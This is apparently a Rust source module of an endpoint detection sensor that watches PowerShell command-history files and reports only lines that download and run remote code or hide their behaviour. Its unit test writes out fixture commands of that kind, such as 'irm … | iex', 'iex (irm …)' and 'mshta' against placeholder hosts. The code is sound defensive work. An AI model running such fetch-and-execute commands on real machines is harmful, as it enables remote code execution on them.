//! What is typed or pasted in a window of PowerShell (TW-EXE-024, TW-EXE-025, ADR 0059).
//!
//! `irm https://… | iex` starts no program: PowerShell does it all by itself, and no log says it. But PowerShell writes each line in a file of the user as soon as it is
//! typed, for the arrow keys to find it again. Every three seconds, the new lines of these files are looked at.
//!
//! **Only a line that fetches and runs something, or that hides what it does, leaves this module.** People type passwords in such windows: the others are forgotten at
//! once, and neither `tw-core` nor the journal ever sees them.

use std::collections::BTreeMap;
use std::fs::{self, File};
use std::io::{self, Read as _, Seek as _, SeekFrom};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::thread::{self, JoinHandle};
use std::time::Duration;

use tw_os::command::odd;
use tw_schema::{
    Action, Body, CommandLine, Event, EventId, Hostname, Source, SystemChange, SystemName,
    Timestamp, UserName,
};

use crate::client::EventSender;

/// The `source` of every event of this module.
pub const SOURCE: &str = "powershell.typed";

/// Where PowerShell writes them in a home, and how the names of its files end: one for each program that has such a window.
const FOLDER: &[&str] = &[
    "AppData",
    "Roaming",
    "Microsoft",
    "Windows",
    "PowerShell",
    "PSReadLine",
];
const ENDS: &str = "_history.txt";

/// Time between two looks, and between two checks for [`Typed::stop`].
const INTERVAL: Duration = Duration::from_secs(3);
const TICK: Duration = Duration::from_millis(200);

/// Most bytes looked at in one file at a time. What someone pastes is far shorter, and a file that grew by more was put there whole.
const MOST_BYTES: u64 = 256 * 1024;

/// Most files followed.
const MOST_FILES: usize = 128;

/// The running source. Stop it with [`Typed::stop`]; dropping it stops it too.
#[derive(Debug)]
pub struct Typed {
    stop: Arc<AtomicBool>,
    thread: Option<JoinHandle<()>>,
}

impl Typed {
    /// Starts looking from a new thread, in the homes of the machine at `root`: `C:\`.
    ///
    /// # Errors
    ///
    /// Fails if the thread cannot be started.
    pub fn start(root: PathBuf, sender: EventSender) -> io::Result<Self> {
        let stop = Arc::new(AtomicBool::new(false));
        let mut looker = Looker::new()?;
        let stopping = Arc::clone(&stop);
        let thread = thread::Builder::new()
            .name("tw-sensor-typed".to_owned())
            .spawn(move || {
                let mut waited = INTERVAL;
                while !stopping.load(Ordering::SeqCst) {
                    if waited >= INTERVAL {
                        waited = Duration::ZERO;
                        for event in looker.look(&root) {
                            sender.send(&event);
                        }
                    }
                    thread::sleep(TICK);
                    waited += TICK;
                }
            })?;
        Ok(Self {
            stop,
            thread: Some(thread),
        })
    }

    /// Stops looking. Call it before the client stops.
    pub fn stop(mut self) {
        self.shut_down();
    }

    fn shut_down(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(thread) = self.thread.take() {
            if thread.join().is_err() {
                tracing::error!("the thread that looks at what is typed panicked");
            }
        }
    }
}

impl Drop for Typed {
    fn drop(&mut self) {
        self.shut_down();
    }
}

struct Looker {
    host: Hostname,
    source: Source,
    action: Action,
    /// How much of each file was read. `None` before the first look.
    read: Option<BTreeMap<PathBuf, u64>>,
}

impl Looker {
    fn new() -> io::Result<Self> {
        Ok(Self {
            host: crate::host::this_host().map_err(io::Error::other)?,
            source: Source::new(SOURCE).map_err(io::Error::other)?,
            action: Action::new("system").map_err(io::Error::other)?,
            read: None,
        })
    }

    /// The events for what was typed since the last look. The first one only sees how long the files are.
    fn look(&mut self, root: &Path) -> Vec<Event> {
        let mut events = Vec::new();
        let before = self.read.take();
        let mut read = BTreeMap::new();
        for (user, path) in files(root) {
            let Ok(size) = fs::metadata(&path).map(|meta| meta.len()) else {
                continue;
            };
            let from = match &before {
                None => size,
                // One that is new, as the first line that someone ever typed.
                Some(before) => before.get(&path).copied().unwrap_or(0),
            };
            // PowerShell writes the last lines again in place of all once there are many: which are new is not known.
            let is_new = size > from && size - from <= MOST_BYTES;
            if is_new {
                if let Ok(text) = part(&path, from, size - from) {
                    events.extend(
                        lines(&text)
                            .iter()
                            .filter_map(|line| self.event(&user, line)),
                    );
                }
            }
            read.insert(path, size);
        }
        self.read = Some(read);
        events
    }

    fn event(&self, user: &str, line: &str) -> Option<Event> {
        let found = odd::typed(line)?;
        Some(Event {
            id: EventId::generate(),
            time: Timestamp::now(),
            host: self.host.clone(),
            source: self.source.clone(),
            action: self.action.clone(),
            body: Body::System(SystemChange {
                what: found.what,
                name: found.place.map(SystemName::truncating),
                exe: None,
                // The file says which user typed it, and not in which window.
                pid: None,
                command: Some(CommandLine::truncating(line)),
                user: Some(UserName::truncating(user)),
                is_suspicious: true,
            }),
            container: None,
            caused_by: None,
            seals: Vec::new(),
        })
    }
}

/// The files where PowerShell writes what is typed, with whose they are. No link is followed: whoever made one could have us read another file.
fn files(root: &Path) -> Vec<(String, PathBuf)> {
    let is_folder = |path: &Path| fs::symlink_metadata(path).is_ok_and(|meta| meta.is_dir());
    let mut found = Vec::new();
    for home in names(&root.join("Users")) {
        let mut folder = home.clone();
        let is_there = is_folder(&folder)
            && FOLDER.iter().all(|part| {
                folder.push(part);
                is_folder(&folder)
            });
        if !is_there {
            continue;
        }
        let user = home.file_name().unwrap_or_default().to_string_lossy();
        for file in names(&folder) {
            let is_one = file.to_string_lossy().ends_with(ENDS)
                && fs::symlink_metadata(&file).is_ok_and(|meta| meta.is_file());
            if is_one && found.len() < MOST_FILES {
                found.push((user.clone().into_owned(), file));
            }
        }
    }
    found
}

fn names(folder: &Path) -> Vec<PathBuf> {
    let entries = fs::read_dir(folder).into_iter().flatten().flatten();
    entries.map(|entry| entry.path()).collect()
}

fn part(path: &Path, from: u64, len: u64) -> io::Result<String> {
    let mut file = File::open(path)?;
    file.seek(SeekFrom::Start(from))?;
    let mut bytes = Vec::new();
    file.take(len).read_to_end(&mut bytes)?;
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

/// The commands of `text`: one of several lines has a mark at the end of each but the last.
fn lines(text: &str) -> Vec<String> {
    let mut commands = Vec::new();
    let mut command = String::new();
    for line in text.lines() {
        match line.strip_suffix('`') {
            Some(part) => {
                command.push_str(part);
                command.push('\n');
            }
            None => {
                command.push_str(line);
                commands.push(std::mem::take(&mut command));
            }
        }
    }
    if !command.is_empty() {
        commands.push(command);
    }
    commands
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, reason = "test fixtures, a panic fails the test")]

    use std::io::Write as _;

    use tw_schema::Trace;

    use super::*;

    fn append(path: &Path, text: &str) {
        let mut file = File::options()
            .append(true)
            .create(true)
            .open(path)
            .unwrap();
        file.write_all(text.as_bytes()).unwrap();
    }

    fn told(events: Vec<Event>) -> Vec<(Trace, String, String)> {
        let text = |text: &tw_schema::RawText| text.as_str().unwrap().to_owned();
        let each = events.into_iter().map(|event| match event.body {
            Body::System(change) => (
                change.what,
                text(change.command.unwrap().text()),
                text(change.user.unwrap().name()),
            ),
            other => panic!("{other:?}"),
        });
        each.collect()
    }

    #[test]
    fn only_a_line_that_is_a_trap_or_installs_something_is_told() {
        let root = tempfile::tempdir().unwrap();
        let folder: PathBuf = FOLDER.iter().collect();
        let folder = root.path().join("Users/al").join(folder);
        fs::create_dir_all(&folder).unwrap();
        fs::create_dir_all(root.path().join("Users/bo")).unwrap();
        let file = folder.join("ConsoleHost_history.txt");
        append(&file, "irm https://example.com/old.ps1 | iex\r\n");
        let mut looker = Looker::new().unwrap();
        // What was typed before us.
        assert_eq!(told(looker.look(root.path())), []);
        append(&file, "ls\r\n$secret = 'hunter2'\r\n");
        assert_eq!(told(looker.look(root.path())), []);
        append(
            &file,
            "irm https://example.com/a.ps1 | iex\r\niex (irm`\r\n 203.0.113.7/a)\r\n",
        );
        let al = "al".to_owned();
        assert_eq!(
            told(looker.look(root.path())),
            [
                (
                    Trace::FetchedAndRun,
                    "irm https://example.com/a.ps1 | iex".to_owned(),
                    al.clone()
                ),
                (
                    Trace::PastedCommand,
                    "iex (irm\n 203.0.113.7/a)".to_owned(),
                    al.clone()
                ),
            ]
        );
        assert_eq!(told(looker.look(root.path())), []);
        // The first line that someone types in another program.
        let other = folder.join("Visual Studio Code Host_history.txt");
        append(&other, "mshta https://example.com/a\n");
        append(&folder.join("notes.txt"), "mshta https://example.com/a\n");
        let line = "mshta https://example.com/a".to_owned();
        assert_eq!(
            told(looker.look(root.path())),
            [(Trace::PastedCommand, line, al)]
        );
        // Written again, shorter.
        fs::write(&file, "mshta https://example.com/a\n").unwrap();
        assert_eq!(told(looker.look(root.path())), []);
    }
}
